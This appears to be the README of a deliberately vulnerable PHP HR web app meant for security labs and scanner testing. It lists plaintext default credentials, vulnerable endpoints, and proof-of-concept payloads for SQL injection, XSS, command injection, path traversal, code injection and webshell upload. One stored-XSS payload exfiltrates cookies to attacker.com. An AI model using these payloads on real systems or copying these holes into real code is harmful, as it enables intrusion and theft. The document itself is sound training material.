# HR Portal — Vulnerable Web App

> **WARNING:** This application is **intentionally vulnerable** and designed for
> security testing, VA tool evaluation, and CTF/lab environments.
> **DO NOT deploy on a public network.**

---

## Quick Start

```bash
cd hrportal
docker-compose up --build -d
```

Open browser: **http://localhost:8888**

Wait ~20 seconds for MySQL to initialise on first run.

---

## Default Credentials

| Username       | Password    | Role     |
|----------------|-------------|----------|
| admin          | admin123    | admin    |
| john.doe       | password123 | employee |
| alice.johnson  | alice456    | manager  |
| grace.taylor   | grace@hr    | hr       |

All credentials are stored as **plain text** in the database.

---

## Endpoints

| URL                        | Description                        |
|----------------------------|------------------------------------|
| `/login.php`               | Login (SQLi, session fixation)     |
| `/index.php`               | Dashboard                          |
| `/search.php?q=`           | Employee search (SQLi + XSS)       |
| `/profile.php?id=`         | Employee profile (IDOR)            |
| `/upload.php`              | File upload (no type check)        |
| `/download.php?file=`      | File download (path traversal)     |
| `/ping.php?host=`          | Network ping (command injection)   |
| `/admin/`                  | Admin dashboard (no auth + eval)   |
| `/admin/users.php`         | User list (plain text passwords)   |
| `/admin/logs.php`          | Activity logs (no auth)            |
| `/admin/comments.php`      | Comments (stored XSS)              |
| `/phpinfo.php`             | PHP info disclosure                |
| `/robots.txt`              | Sensitive path disclosure          |
| `/.env`                    | Exposed credentials file           |
| `/config.php`              | Hardcoded credentials              |
| `/backup/backup.sql`       | Database dump                      |
| `/uploads/`                | Directory listing + webshell exec  |

---

## Key PoC Payloads

### SQL Injection — Login bypass
```
Username: admin' OR '1'='1'--
Password: anything
```

### SQL Injection — UNION dump users table
```
GET /search.php?q=' UNION SELECT 1,username,password,email,role,department,salary,phone,address,national_id,hire_date FROM users--
```

### Reflected XSS
```
GET /search.php?q=<script>alert(document.cookie)</script>
```

### Stored XSS (Admin Comments)
```
POST /admin/comments.php
content=<img src=x onerror="fetch('http://attacker.com/?c='+document.cookie)">
```

### Command Injection
```
GET /ping.php?host=127.0.0.1; id
GET /ping.php?host=127.0.0.1; cat /etc/passwd
GET /ping.php?host=127.0.0.1; cat /var/www/html/.env
```

### Path Traversal
```
GET /download.php?file=../../../etc/passwd
GET /download.php?file=../.env
GET /download.php?file=../backup/backup.sql
```

### Code Injection (eval / SSTI) — Admin Report
```
POST /admin/
report_name=<?php system('id'); ?>
report_name=<?php system($_GET['cmd']); ?>
```

### IDOR — Access any employee
```
GET /profile.php?id=1   (admin)
GET /profile.php?id=5   (manager)
GET /profile.php?id=10  (hr manager)
```

### Parameter Tampering — Role escalation
```
GET /profile.php?id=1&role=admin
```

### PHP Webshell Upload
```bash
echo '<?php system($_GET["cmd"]); ?>' > shell.php
# Upload via /upload.php
# Execute: http://localhost:8888/uploads/shell.php?cmd=id
```

### Session Fixation
```
1. Note your PHPSESSID before login
2. Login with admin/admin123
3. Same session ID is reused (not regenerated)
```

---

## Stopping / Cleanup

```bash
docker-compose down          # Stop containers
docker-compose down -v       # Stop + remove volumes (wipe DB)
```
